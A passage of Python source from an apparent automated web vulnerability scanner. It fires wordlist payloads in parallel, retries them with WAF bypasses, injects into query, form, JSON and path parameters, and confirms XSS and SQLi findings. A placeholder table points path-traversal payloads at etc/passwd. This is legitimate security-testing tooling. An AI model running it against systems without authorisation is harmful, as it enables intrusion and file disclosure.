                    print(f"    🔧 Using {len(all_payloads)} INTERNAL fallback payloads for {vuln_type.upper()}")
            else:
                if self.verbose:
                    print(f"    ⚠️ No payloads available for {vuln_type} (external or internal)")
                return

        # Sort and unique (sort | uniq)
        unique_payloads = sorted(list(set(all_payloads)))

        if self.verbose:
            source_type = "external" if external_loaded else "internal"
            print(f"    📊 Total unique payloads: {len(unique_payloads)} ({source_type})")

        # Limita payloads da testare
        payloads_to_test = unique_payloads[:max_payloads_per_list * 2]

        # ⚡ PARALLELIZZAZIONE PAYLOAD TESTING
        # Se abbiamo molti payload (>5), testa in parallelo
        if len(payloads_to_test) > 5:
            tested_count = self._test_payloads_parallel(
                endpoint, param, payloads_to_test, vuln_type, tested_payloads,
                max_workers=3  # 3 payload in parallelo
            )
        else:
            # SEQUENZIALE: per pochi payload
            tested_count = 0
            for payload in payloads_to_test:
                if tested_count >= max_payloads_per_list * 2:
                    break

                # ⚡ Rate limiting
                self.rate_limiter.wait()

                # Test without bypass first
                success = self.test_single_payload(endpoint, param, payload, vuln_type, None)

                # Niente evasione on-demand qui (vedi _BYPASS_VULN_COMPAT):
                # evasione iniezione = payload-level, non bypass di PATH (#49).
                if not success and self.bypass_manager and self.bypass_manager.validated_bypasses:
                    # Test with each compatible, deduplicated bypass (capped to prevent explosion)
                    for bp_idx, bypass in enumerate(self._unique_bypasses_for_vuln(vuln_type)):
                        if bp_idx >= 10:
                            break
                        if self._skip_current_test:
                            break
                        if self.verbose:
                            print(f"      🔧 Applying bypass: {bypass['type']}")

                        self.rate_limiter.wait()
                        success = self.test_single_payload(endpoint, param, payload, vuln_type, bypass)
                        if success:
                            break  # Stop trying bypasses once one works

                tested_count += 1
                tested_payloads.add(payload)

                # Incrementa contatore performance
                self.performance_monitor.increment_payloads()

        if self.verbose:
            print(f"    ✅ Tested {tested_count} unique payloads for {vuln_type}")

    @staticmethod
    def _chunk(seq, size):
        """Yield successive ``size``-length chunks of ``seq`` (size clamped >= 1)."""
        size = max(1, int(size))
        for i in range(0, len(seq), size):
            yield seq[i:i + size]

    # Free-text HTML input types: whatever the user types can be reflected
    # into the page, so they are reflected-XSS sinks. '' / None default to
    # text (a type-less <input> is a text field).
    _TEXT_REFLECTABLE_INPUT_TYPES = frozenset(
        {'', 'text', 'search', 'url', 'email', 'tel', 'textarea'}
    )

    @classmethod
    def _is_text_reflectable_input(cls, input_type):
        """True if a form input is a free-text (reflected-XSS) sink.

        A form field has no value at analysis time, so the reflection check in
        ParameterAnalyzer.analyze_parameter (STEP 1) cannot fire; and when the
        field name also matches an injection pattern (e.g. a search ``query``
        matches the SQLi/XPath name patterns) the unknown-parameter XSS
        fallback is suppressed too. The textbook reflected XSS on a search box
        was missed for exactly this reason. Form-level input typing lets us
        route XSS regardless — the verifier then confirms or rejects it.
        """
        return (input_type or '').strip().lower() in cls._TEXT_REFLECTABLE_INPUT_TYPES

    @staticmethod
    def _build_form_record(source_url, action, method, parameters):
        """Build the summary record for a parsed HTML form.

        Pure/testable: ``parameters`` is the endpoint's parameter list; only
        named inputs are recorded. Kept separate from analyze_forms_immediately
        so the summary's form reporting can be tested without the network.
        """
        return {
            'url': action,
            'method': method,
            'action': action,
            'inputs': [p['name'] for p in parameters if p.get('name')],
            'source_page': source_url,
        }

    @staticmethod
    def _next_discovery_rate(current_rate, status_code, floor):
        """Pure WAF-aware step for the discovery rate limiter.

        Discovery fires lightweight HEAD existence probes on their own faster
        budget (see ``discovery_rate_limiter``). Only a genuine server
        overload/rate-limit signal should slow it down:

          * 429 (Too Many Requests) / 503 (Service Unavailable) → halve the
            rate, but never below ``floor``.
          * Everything else, including 403/401 → unchanged. A 403 is an
            interesting discovery *result* (a guarded path answered promptly),
            not a throttle signal, so reacting to it would waste time.
        """
        if status_code in (429, 503):
            return max(floor, current_rate / 2)
        return current_rate

    @staticmethod
    def _discovery_should_abort(done, timeouts, min_sample, max_ratio):
        """Pure tarpit check: should endpoint discovery give up?

        Returns True only once at least ``min_sample`` probes have completed and
        the fraction that timed out is at least ``max_ratio``. Below the sample
        size (or with ``done == 0``) it never aborts, so a few slow paths don't
        kill an otherwise healthy scan.
        """
        if done < min_sample or done <= 0:
            return False
        return (timeouts / done) >= max_ratio

    def _run_payload_batch(self, endpoint, param, payloads, vuln_type, baseline_text):
        """Test a batch of payloads concurrently (no bypass).

        Returns ``[(payload, success), ...]`` in completion order. Each task
        still honors the shared rate limiter, so total request rate is bounded;
        parallelism only hides per-request latency. Exceptions are logged and
        reported as a failure for that payload instead of aborting the batch.
        """
        results = []

        def _one(p):
            # Issue #75: check the skip flag INSIDE each worker (not just at
            # batch boundaries) so a Ctrl+C short-circuits every pending
            # payload in the batch after the first in-flight request
            # completes. Pre-fix: the flag was only consulted between
            # batches of `_payload_workers` → a Ctrl+C on batch 1 still
            # paid for batch 1's remaining N-1 payloads.
            if getattr(self, '_skip_current_test', False):
                return p, False
            self.rate_limiter.wait()
            # Second check after rate-limit wait (which can sleep seconds on
            # low rps). Catches a Ctrl+C that arrived during the wait.
            if getattr(self, '_skip_current_test', False):
                return p, False
            ok = self.test_single_payload(
                endpoint, param, p, vuln_type, None,
                baseline_response=baseline_text,
            )
            self.performance_monitor.increment_payloads()
            return p, ok

        workers = min(self._payload_workers, len(payloads)) or 1
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as executor:
            future_to_payload = {executor.submit(_one, p): p for p in payloads}
            for future in concurrent.futures.as_completed(future_to_payload):
                try:
                    results.append(future.result())
                except Exception as e:
                    logger.error(f"Parallel payload error: {e}")
                    self.performance_monitor.increment_errors()
                    results.append((future_to_payload[future], False))
        return results

    def _test_payloads_parallel(self, endpoint, param, payloads, vuln_type, tested_payloads, max_workers=3):
        """
        Testa payload in parallelo usando ThreadPoolExecutor.

        Args:
            endpoint: Endpoint dictionary
            param: Parameter dictionary
            payloads: Lista di payload da testare
            vuln_type: Tipo di vulnerabilità
            tested_payloads: Set di payload già testati
            max_workers: Numero di thread paralleli

        Returns:
            Numero di payload testati
        """
        tested_count = 0

        def test_payload_wrapper(payload):
            """Wrapper per testare singolo payload (per ThreadPoolExecutor)"""
            # Rate limiting
            self.rate_limiter.wait()

            # Test without bypass first
            success = self.test_single_payload(endpoint, param, payload, vuln_type, None)

            # Niente evasione on-demand qui (vedi _BYPASS_VULN_COMPAT):
            # evasione iniezione = payload-level, non bypass di PATH (#49).
            # Se non ha successo, prova con bypass compatibili e deduplicati per tipo
            if not success and self.bypass_manager and self.bypass_manager.validated_bypasses:
                for bp_idx, bypass in enumerate(self._unique_bypasses_for_vuln(vuln_type)):
                    if bp_idx >= 10:
                        break
                    self.rate_limiter.wait()
                    success = self.test_single_payload(endpoint, param, payload, vuln_type, bypass)
                    if success:
                        break  # Stop trying bypasses once one works

            # Incrementa contatore performance
            self.performance_monitor.increment_payloads()
            return payload, success

        # Esegui in parallelo
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Sottometti tutti i task
            future_to_payload = {
                executor.submit(test_payload_wrapper, payload): payload
                for payload in payloads
            }

            # Processa risultati man mano che completano
            for future in concurrent.futures.as_completed(future_to_payload):
                try:
                    payload, success = future.result()
                    tested_payloads.add(payload)
                    tested_count += 1

                    if success and self.verbose:
                        print(f"      ✅ Payload succeeded: {payload[:30]}...")
                except Exception as e:
                    logger.error(f"Error in parallel payload testing: {e}", exc_info=True)
                    self.performance_monitor.increment_errors()

        return tested_count

    # Third-party wordlists (PayloadsAllTheThings, fuzzdb, user-local personale)
    # ship LFI/path-traversal payloads with literal placeholder tokens that no
    # one resolves at runtime. Left unsubstituted these go out as e.g.
    # ``../../{FILE}`` and every server 404s them: pure wasted HTTP volume.
    # We fix them in-memory at load time rather than editing upstream files
    # (git pull would overwrite them). Mirrors the same table in
    # extensions/payload_manager.py.
    _WORDLIST_PLACEHOLDERS = {
        # LFI / path-traversal targets
        '{FILE}': 'etc/passwd',
        '{PATH}': 'etc/passwd',
        '{FILENAME}': 'passwd',
        # Open-redirect placeholders. All collapse to the canary host used by
        # detection/open_redirect_context.py (orcanary.example — RFC 2606
        # reserved `.example` TLD, non-routable). This way wordlist-driven
        # legacy detection and the context detector agree on the same marker,
        # and the two placeholder styles ({target} and bare example.com /
        # google.com from PayloadsAllTheThings) both resolve to a unique,
        # unmistakable host — not a real third-party domain.
        '{target}': 'orcanary.example',
        '{TARGET}': 'orcanary.example',
        'example.com': 'orcanary.example',
        'google.com': 'orcanary.example',
    }

    @classmethod
    def _substitute_wordlist_placeholders(cls, line):
        """Resolve known placeholder tokens inside a wordlist line."""
        for token, replacement in cls._WORDLIST_PLACEHOLDERS.items():
            if token in line:
                line = line.replace(token, replacement)
        return line

    def _is_valid_payload(self, payload):
        """
        Valida un payload prima di testarlo.

        Skippa:
        - Payload vuoti o troppo lunghi (>10k)
        - Payload con caratteri non-printable
        - Payload già testati (hash check)

        Returns:
            True se payload è valido, False altrimenti
        """
        # Controllo lunghezza
        if not payload or len(payload) > 10000:
            return False

        # Controllo caratteri printable (permetti alcuni caratteri speciali comuni)
        # Permettiamo: lettere, numeri, spazi, punteggiatura comune, newline, tab
        try:
            # Verifica se contiene troppi caratteri non-ASCII o control characters
            non_printable = sum(1 for c in payload if ord(c) < 32 and c not in '\n\r\t')
            if non_printable > len(payload) * 0.3:  # Max 30% caratteri non-printable
                return False
        except:
            return False

        # NOTE: Payload dedup is now handled per-endpoint in test_vulnerability_immediately()
        # to avoid blocking the same payload from being tested on different URLs.
        # Global dedup was causing missed detections (e.g. same SQLi payload skipped
        # on /sqli_blind/ after being tested on /sqli/).

        return True
    
    def _print_vuln_box(self, vuln_type, endpoint_url, param_name, method, payload,
                        status_code, content_len, confidence, bypass_type=None,
                        extra_lines=None, verification_status_override=None,
                        evidence=None, param_location=None, path_index=None):
        """Standardised 'VULNERABILITY DETECTED' box shared by all detection paths.

        Centralises the verbose finding output so every detector (legacy flat
        loop, context-aware XSS, ...) prints an identical box. ``extra_lines`` is
        an optional list of strings rendered as additional ``│`` rows before the
        closing border (e.g. the XSS context sub-type).

        ``verification_status_override`` must be forwarded by callers that
        already proved the finding (context-aware detectors); without it the
        banner would recompute from the 'heuristic' default and silently hide
        legitimate confirmed cases that happen to have a 0-byte body (a 302
        open-redirect, an API-level HPP on a redirect), diverging from the JSON
        record written by ``log_vulnerability``.

        ``evidence`` must mirror the string written to the JSON record so the
        banner applies the same type-specific downgrades (currently: CORS
        reflection without credentials).
        """
        if not self.verbose:
            return
        meta = VulnerabilityLogger.get_vuln_metadata(vuln_type)
        # Apply the same downgrades that log_vulnerability() will apply, so
        # the printed banner matches the JSON record. Without this the console
        # kept shouting MEDIUM/75% while the record was saved as INFO/25%.
        eff_sev, eff_cvss, eff_conf, verification_status, fp_indicators = \
            self.vuln_logger.compute_effective_findings(
                vuln_type, status_code, content_len, payload, confidence,
                endpoint_url, param_name,
                verification_status_override=verification_status_override,
                evidence=evidence,
            )
        # Hide fully-downgraded unconfirmed findings from the console unless
        # the operator explicitly asked for --debug detail. The entry still
        # lands in the JSON for post-run review.
        _hide = (
            verification_status in (
                'blocked_unconfirmed',
                'unconfirmed_no_variance',
                'unconfirmed_empty_body',
            )
            or eff_sev == 'INFO'
        )
        if _hide and not getattr(self, 'debug', False):
            return
        conf_bar = VulnerabilityLogger.confidence_bar(eff_conf)
        sev_icon = VulnerabilityLogger.SEVERITY_ICONS.get(eff_sev, '⚪')
        bypass_info = f" via {bypass_type}" if bypass_type else ""
        verify_cmd = VulnerabilityLogger.generate_verification_hint(
            vuln_type, endpoint_url, param_name, method, payload,
            param_location=param_location, path_index=path_index,
        )
        print(f"      ┌──────────────────────────────────────────────────────────")
        print(f"      │ 🚨 VULNERABILITY DETECTED{bypass_info}")
        print(f"      │ Type:       {vuln_type.upper()} ({meta['cwe_id']})")
        print(f"      │ Severity:   {sev_icon} {eff_sev} [CVSS {eff_cvss}]")
        print(f"      │ OWASP:      {meta['owasp']}")
        print(f"      │ Confidence: {conf_bar}")
        print(f"      │ Endpoint:   {endpoint_url}")
        # Issue: path segments get a synthetic ``path_id_N`` label for
        # internal dedup — it's meaningless to operators. Render the real
        # segment value instead so the banner matches the Verify URL.
        if param_location == 'path' and path_index is not None:
            seg_value = VulnerabilityLogger._extract_path_segment(endpoint_url, path_index)
            if seg_value is not None:
                print(f"      │ Parameter:  path segment #{path_index} = {seg_value} ({method})")
            else:
                print(f"      │ Parameter:  {param_name} ({method})")
        else:
            print(f"      │ Parameter:  {param_name} ({method})")
        # Issue #88: payload wrap in the box instead of hard truncation at 60.
        # Long payloads (URL-encoded XSS, SQLi UNION, polyglots) were being
        # cut mid-vector making the operator chase the JSON for the real
        # string. Now wrap on subsequent indented lines up to a sane cap.
        _PAYLOAD_WIDTH = 55           # fits comfortably inside the box
        _MAX_PAYLOAD_LINES = 6        # hard stop if the payload is huge
        _MAX_PAYLOAD_CHARS = _PAYLOAD_WIDTH * _MAX_PAYLOAD_LINES
        if len(payload) <= _PAYLOAD_WIDTH:
            print(f"      │ Payload:    {payload}")
        else:
            shown = payload if len(payload) <= _MAX_PAYLOAD_CHARS else \
                (payload[:_MAX_PAYLOAD_CHARS] +
                 f"... [+{len(payload) - _MAX_PAYLOAD_CHARS} chars]")
            chunks = [shown[i:i + _PAYLOAD_WIDTH]
                      for i in range(0, len(shown), _PAYLOAD_WIDTH)]
            print(f"      │ Payload:    {chunks[0]}")
            for chunk in chunks[1:]:
                print(f"      │             {chunk}")
        print(f"      │ Response:   {status_code} ({content_len} bytes)")
        if fp_indicators:
            for fp in fp_indicators:
                print(f"      │ ⚠️  {fp}")
        if verify_cmd:
            print(f"      │ Verify:     {verify_cmd}")
        print(f"      │ 📁 Saved to: {self.vuln_logger.get_output_dir()}")
        for line in (extra_lines or []):
            print(f"      │ {line}")
        print(f"      └──────────────────────────────────────────────────────────")

    @staticmethod
    def _match_in_live_tag(response_text, match_start):
        """True if ``match_start`` sits inside a LIVE (unescaped) HTML tag.

        The nearest preceding literal ``<`` must start a real tag (followed by a
        tag-name char or ``/``) with no ``>`` closing it before the offset. An
        HTML-escaped ``&lt;img ...`` has no literal ``<`` starting a tag there,
        so an ``onerror=`` / ``javascript:`` sitting in escaped text returns
        False (it is inert, not executable).
        """
        lt = response_text.rfind('<', 0, match_start)
        if lt == -1:
            return False
        gt = response_text.rfind('>', 0, match_start)
        if gt > lt:
            return False  # a '>' closed the tag before this offset
        nxt = response_text[lt + 1:lt + 2]
        return nxt.isalpha() or nxt == '/'

    def _vuln_type_enabled(self, vuln_type):
        """True if ``vuln_type`` should be tested given the selection flags.

        ``self.enabled_vuln_types`` is ``None`` by default (test everything,
        unchanged behaviour); when a set is configured, only its members run.
        Safe when the attribute is unset (e.g. objects built via ``__new__``).
        """
        enabled = getattr(self, 'enabled_vuln_types', None)
        if enabled is None:
            return True
        return (vuln_type or '').lower() in enabled

    def _augment_with_endpoint_oneshots(self, vulns, endpoint):
        """Append shape-based opportunistic predictions whose dispatch lives
        inside :meth:`test_vulnerability_immediately` (or is reachable from
        it via :meth:`scan_seeded_endpoints`) but that are not emitted by
        the behavioural predictor.

        Covers three endpoint-level one-shot detectors:

        * **mass_assignment** — state-changing endpoint (POST/PATCH/PUT)
          with a non-empty param dict. Score 60: shape heuristic, mirrors
          the seeded-endpoint path's default confidence.
        * **prototype_pollution (SSPP)** — Node.js tech fingerprint or
          JSON content-type gives score 60. No prediction when neither
          signal matches: SSPP's own dispatch would also skip, so
          predicting it would be misleading.
        * **cors** — universal (every endpoint eligible). Score 55:
          CORS misconfigs are common, but the detector reads only
          response headers, so false alarms are impossible — mid
          confidence is honest for an entry-point prediction.

        Each is appended idempotently: a type already present in ``vulns``
        (e.g. explicitly supplied by :meth:`scan_seeded_endpoints`) is
        left alone. The detectors themselves dedup per endpoint, so
        appending the same prediction per-param is harmless.

        Dispatch-dedup vs verbose-dedup: the one-shot *detectors* already
        skip second runs on the same endpoint URL, so the prediction is
        structurally redundant beyond the first parameter of an endpoint.
        This method also suppresses the SECOND+ appends per endpoint URL
        so the verbose predicted-vulnerabilities print does not repeat
        the same one-shot lines for every parameter of a 20-input form.
        """
        vulns = list(vulns or [])
        has_params = bool(endpoint.get('parameters'))

        def _already_has(t):
            return any((v or {}).get('type') == t for v in vulns)

        # Verbose-dedup across parameters of the same endpoint URL.
        # Keyed on the normalised endpoint URL so cross-method calls on
        # the same path (GET/POST/PUT …/users) share the dedup cell —
        # the dispatchers themselves dedup only on URL, so predictions
        # aligned on URL stay consistent with real-world runs.
        if not hasattr(self, '_oneshot_predicted_endpoints'):
            self._oneshot_predicted_endpoints = set()
        ep_url = endpoint.get('url') or ''
        ep_key = self.normalize_url(ep_url) or ep_url
        if ep_key and ep_key in self._oneshot_predicted_endpoints:
            return vulns
        if ep_key:
            self._oneshot_predicted_endpoints.add(ep_key)

        method = (endpoint.get('method') or 'GET').upper()

        # mass_assignment — state-changing shape.
        if (MA_CONTEXT_AVAILABLE
                and self._vuln_type_enabled('mass_assignment')
                and method in ('POST', 'PATCH', 'PUT')
                and has_params
                and not _already_has('mass_assignment')):
            vulns.append({
                'type': 'mass_assignment',
                'confidence': 60,
                'evidence': (f"{method} endpoint with {len(endpoint['parameters'])} "
                             "param(s) — state-changing shape, candidate for MA probe"),
                'source': 'shape-heuristic',
            })

        # prototype_pollution — tech-stack / content-type gate.
        if (PP_CONTEXT_AVAILABLE
                and self._vuln_type_enabled('prototype_pollution')
                and not _already_has('prototype_pollution')):
            tech_hints = getattr(self, 'technology_hints', {}) or {}
            tech_lang = (tech_hints.get('language') or '').lower()
            tech_fw = (tech_hints.get('framework') or '').lower()
            is_nodeish = (
                tech_lang in ('nodejs', 'node', 'javascript', 'js')
                or any(fw in tech_fw for fw in ('express', 'fastify', 'koa', 'hapi', 'nest'))
            )
            ctype = (endpoint.get('content_type') or '').lower()
            body_type = (endpoint.get('body_type') or '').lower()
            is_json = body_type == 'json' or 'application/json' in ctype
            if is_nodeish and is_json:
                evidence = (f"Node-ish stack ({tech_lang or 'hint'}) / JSON boundary "
                            f"({ctype or 'inferred'}) — candidate for SSPP probe")
            elif is_nodeish:
                evidence = f"Node-ish stack ({tech_lang}) — candidate for SSPP probe"
            elif is_json:
                evidence = "JSON-body endpoint — candidate for SSPP probe"
            else:
                # Neither shape signal: SSPP dispatch in crawl_page would
                # also skip, so no prediction here. Seeded endpoints are
                # handled by scan_seeded_endpoints calling SSPP directly.
                evidence = None
            if evidence is not None:
                vulns.append({
                    'type': 'prototype_pollution',
                    'confidence': 60,
                    'evidence': evidence,
                    'source': 'shape-heuristic',
                })

        # cors — universal eligibility, reads only response headers.
        if (CORS_CONTEXT_AVAILABLE
                and self._vuln_type_enabled('cors')
                and not _already_has('cors')):
            vulns.append({
                'type': 'cors',
                'confidence': 55,
                'evidence': 'universal endpoint-level probe (Origin reflection + preflight)',
                'source': 'shape-heuristic',
            })

        return vulns

    def _make_inject(self, endpoint, param, keep_non_200=True, preserve_encoding=False):
        """Build an ``inject(value)`` closure for the context engines.

        Sends ``value`` as ``param`` and returns the response body (or None),
        preserving sibling parameters. Supports three transports:
          - GET query string;
          - form-urlencoded POST;
          - JSON-body POST, when the endpoint declares JSON
            (``body_type == 'json'`` or a JSON ``content_type``) — needed to
            test modern REST/JSON APIs (e.g. a login endpoint's ``email`` field).
        Returns (inject, last) where ``last['response']`` holds the last
        response for finding metadata. ``keep_non_200=False`` makes inject return
        None on a non-200 status (XSS: a payload on a non-200 page cannot run);
        SQLi keeps non-200 bodies (error-based / auth-bypass live there).

        ``preserve_encoding=True`` keeps ``%`` as a safe char when quoting the
        GET value, so a payload that ALREADY carries percent-escapes (LFI
        ``..%2f..``, ``..%c0%af..``, RCE ``%0a``) is not double-encoded into
        literal ``%252f`` text on the wire. XSS/SQLi leave it False because their
        payloads may contain a literal ``%`` (e.g. SQL ``LIKE '%'``) that must be
        encoded. Only the value is affected; sibling params are always quoted.
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = (endpoint.get('method') or 'GET').upper()
        ctype = (endpoint.get('content_type') or '').lower()
        is_json = endpoint.get('body_type') == 'json' or 'application/json' in ctype
        _safe = '%/' if preserve_encoding else '/'
        # Path-segment params carry a synthetic label (path_id_N, path_uuid_N,
        # path_b64_N, path_token_N) that the backend never reads — the real
        # injection surface is the URL segment at ``path_index``. Route these
        # through _build_path_segment_url instead of appending the label as a
        # query key (which the historic code did, wasting every payload and
        # feeding the verifier a constant response that stacked into FPs).
        param_location = param.get('location', 'query')
        path_index = param.get('path_index')
        is_path_seg = (param_location == 'path' and path_index is not None)
        last = {}

        def _siblings():
            return {p.get('name', ''): effective_param_value(p, '')
                    for p in endpoint.get('parameters', [])
                    if p.get('name') and p.get('name') != param_name
                    and p.get('location') != 'path'}

        def inject(value):
            try:
                self.rate_limiter.wait()
                if is_path_seg and method == 'GET':
                    url = self._build_path_segment_url(
                        base_url, path_index, value, endpoint, param_name
                    )
                    if url is None:
                        return None
                    resp = self.session.get(url, timeout=self.http_timeout, verify=False, allow_redirects=True)
                elif method == 'GET':
                    sep = '&' if '?' in base_url else '?'
                    url = f"{base_url}{sep}{param_name}={urllib.parse.quote(value, safe=_safe)}"
                    for n, v in _siblings().items():
                        url += f"&{urllib.parse.quote(n)}={urllib.parse.quote(v)}"
                    resp = self.session.get(url, timeout=self.http_timeout, verify=False, allow_redirects=True)
                elif is_path_seg:
                    # Path-segment params on POST endpoints are nonsensical —
                    # the segment lives in the URL, not the body. Skip rather
                    # than leaking the synthetic label into post_data.
                    return None
                elif is_json:
                    body = {param_name: value}
                    body.update(_siblings())
                    resp = self.session.post(base_url, json=body, timeout=self.http_timeout,
                                             verify=False, allow_redirects=True)
                else:
                    data = {param_name: value}
                    data.update(_siblings())
                    resp = self.session.post(base_url, data=data, timeout=self.http_timeout,
                                             verify=False, allow_redirects=True)
                self.performance_monitor.increment_requests()
                self.performance_monitor.increment_payloads()
                last['response'] = resp
                if not keep_non_200 and resp.status_code != 200:
                    return None
                return resp.text or ""
            except Exception as e:
                logger.debug(f"context inject error: {e}")
                return None

        return inject, last

    def _make_send(self, endpoint, param, allow_redirects=False, preserve_encoding=True):
        """Build a ``send(value) -> response|None`` closure for engines that need
        the raw response (status + headers), not just the body.

        Used by open-redirect (must see the 3xx Location) and CRLF (must see the
        injected response header) — so ``allow_redirects`` defaults to False and
        ``preserve_encoding`` to True (CRLF ``%0d%0a`` must reach the server
        intact). Sibling params are preserved; GET/form/JSON transports mirror
        :meth:`_make_inject`.
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = (endpoint.get('method') or 'GET').upper()
        ctype = (endpoint.get('content_type') or '').lower()
        is_json = endpoint.get('body_type') == 'json' or 'application/json' in ctype
        _safe = '%/' if preserve_encoding else '/'
        # Path-segment safety: see _make_inject for the rationale.
        param_location = param.get('location', 'query')
        path_index = param.get('path_index')
        is_path_seg = (param_location == 'path' and path_index is not None)

        def _siblings():
            return {p.get('name', ''): effective_param_value(p, '')
                    for p in endpoint.get('parameters', [])
                    if p.get('name') and p.get('name') != param_name
                    and p.get('location') != 'path'}

        def send(value):
            try:
                self.rate_limiter.wait()
                if is_path_seg and method == 'GET':
                    url = self._build_path_segment_url(
                        base_url, path_index, value, endpoint, param_name
                    )
                    if url is None:
                        return None
                    resp = self.session.get(url, timeout=self.http_timeout, verify=False,
                                            allow_redirects=allow_redirects)
                elif method == 'GET':
                    sep = '&' if '?' in base_url else '?'
                    url = f"{base_url}{sep}{param_name}={urllib.parse.quote(value, safe=_safe)}"
                    for n, v in _siblings().items():
                        url += f"&{urllib.parse.quote(n)}={urllib.parse.quote(v)}"
                    resp = self.session.get(url, timeout=self.http_timeout, verify=False,
                                            allow_redirects=allow_redirects)
                elif is_path_seg:
                    # Path segments do not live in POST bodies — skip.
                    return None
                elif is_json:
                    body = {param_name: value}
                    body.update(_siblings())
                    resp = self.session.post(base_url, json=body, timeout=self.http_timeout,
                                             verify=False, allow_redirects=allow_redirects)
                else:
                    data = {param_name: value}
                    data.update(_siblings())
                    resp = self.session.post(base_url, data=data, timeout=self.http_timeout,
                                             verify=False, allow_redirects=allow_redirects)
                self.performance_monitor.increment_requests()
                self.performance_monitor.increment_payloads()
                return resp
            except Exception as e:
                logger.debug(f"context send error: {e}")
                return None

        return send

    def _xss_context_scan(self, endpoint, param, baseline_text=None):
        """Context-aware XSS detection for a single parameter.

        Builds an ``inject(value)`` closure (mirroring :meth:`test_single_payload`'s
        GET/POST construction) and runs the probe -> classify-context ->
        context-matched-payload -> confirm-breakout process. On a confirmed
        breakout the finding is recorded (with its context sub-type) and ``True``
        is returned; otherwise ``False`` and the caller falls back to the flat
        payload loop. Confirmation requires an UNESCAPED structural character,
        so a reflected-but-encoded parameter yields ``False`` (no false positive).
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')

        if self._is_circuit_broken(base_url, param_name):
            return False

        # XSS: a payload on a non-200 page can't execute in a browser -> drop it.
        inject, last = self._make_inject(endpoint, param, keep_non_200=False)

        finding = probe_and_confirm_xss(inject)
        if not finding:
            return False

        resp = last.get('response')
        status = resp.status_code if resp is not None else 200
        length = len(resp.content) if resp is not None else 0

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url,
            'parameter': param_name,
            'vulnerability_type': 'xss',
            'payload': finding.payload,
            'context': finding.context.value,
            'evidence': finding.evidence,
            'bypass_used': None,
            'response_status': status,
            'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'),
            'confidence': finding.confidence,
        })
        try:
            self.vuln_logger.log_vulnerability(
                endpoint=base_url,
                parameter=param_name,
                payload=finding.payload,
                vulnerability_type='xss',
                bypass_used=None,
                response_status=status,
                response_length=length,
                method=method,
                headers=dict(resp.request.headers) if resp is not None else {},
                confidence=finding.confidence,
                context=finding.context.value,
                evidence=finding.evidence,
                verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"xss_context log error: {e}")

        # Standardised finding box (identical format to every other detector),
        # with the typed context carried as an in-box extra line.
        self._print_vuln_box('xss', base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"Context:    {finding.context.value} — {finding.evidence}"],
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        # Feed the learning DB: record the confirmed breakout per XSS context so
        # evidence_weights learns which contexts yield real hits (keyed by
        # context, tool='crawler'). record_evidence_weight carries both tool and
        # context — unlike record_technique_outcome, which hardcodes traceroute.
        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid,
                    evidence_type=f'xss.{finding.context.value}',
                    tool='crawler',
                    lr=conf / (100 - conf),   # confidence -> likelihood ratio
                    true_positive=True,
                    context=finding.context.value,
                )
            except Exception as e:
                logger.debug(f"xss_context learning_db record failed: {e}")

        return True

    def _sqli_context_scan(self, endpoint, param, baseline_text=None):
        """Technique-aware SQLi detection for one parameter (see sqli_context).

        Builds an inject(value) closure and runs probe -> type technique
        (error/union/boolean) -> confirm EXECUTION. Records the finding (with
        its technique sub-type and the learning_db evidence weight) and returns
        True on a confirmed finding; otherwise False and the caller falls back
        to the legacy SQLi path (timing/boolean/union/error + sqlmap).
        """
        base_url = endpoint['url']
        param_name = param['name']
        method = endpoint.get('method', 'GET')
        if self._is_circuit_broken(base_url, param_name):
            return False

        # SQLi: keep non-200 bodies — error-based and auth-bypass evidence lives
        # in 4xx/5xx responses (e.g. a 401 login that flips to 200 on bypass).
        inject, last = self._make_inject(endpoint, param, keep_non_200=True)

        original_value = effective_param_value(param, '1') or '1'
        finding = probe_and_confirm_sqli(inject, original_value=original_value,
                                         baseline_text=baseline_text)
        if not finding:
            return False

        resp = last.get('response')
        status = resp.status_code if resp is not None else 200
        length = len(resp.content) if resp is not None else 0

        self.performance_monitor.increment_vulnerabilities()
        self.results['vulnerability_test_results'].append({
            'endpoint': base_url, 'parameter': param_name, 'vulnerability_type': 'sqli',
            'payload': finding.payload, 'context': finding.technique.value,
            'evidence': finding.evidence, 'dbms': finding.dbms, 'bypass_used': None,
            'response_status': status, 'response_length': length,
            'timestamp': time.strftime('%H:%M:%S'), 'confidence': finding.confidence,
        })
        try:
            self.vuln_logger.log_vulnerability(
                endpoint=base_url, parameter=param_name, payload=finding.payload,
                vulnerability_type='sqli', bypass_used=None, response_status=status,
                response_length=length, method=method,
                headers=dict(resp.request.headers) if resp is not None else {},
                confidence=finding.confidence, context=finding.technique.value,
                evidence=finding.evidence, verification_status_override='confirmed',
                param_location=param.get('location'),
                path_index=param.get('path_index'),
            )
        except Exception as e:
            logger.debug(f"sqli_context log error: {e}")

        ctx = f"Technique:  {finding.technique.value}"
        if finding.dbms:
            ctx += f" ({finding.dbms})"
        self._print_vuln_box('sqli', base_url, param_name, method, finding.payload,
                             status, length, finding.confidence,
                             extra_lines=[f"{ctx} — {finding.evidence}"],
                             param_location=param.get('location'),
                             path_index=param.get('path_index'))

        _ldb = getattr(self, 'learning_db', None)
        _sid = getattr(self, 'scan_id', None)
        if _ldb and _sid is not None:
            try:
                conf = max(1, min(99, int(finding.confidence)))
                _ldb.record_evidence_weight(
                    scan_id=_sid, evidence_type=f'sqli.{finding.technique.value}',
                    tool='crawler', lr=conf / (100 - conf), true_positive=True,
                    context=finding.technique.value,
                )
            except Exception as e:
                logger.debug(f"sqli_context learning_db record failed: {e}")
        return True

    def _ssti_context_scan(self, endpoint, param, baseline_text=None):
        """Engine-aware SSTI detection for one parameter (see ssti_context).

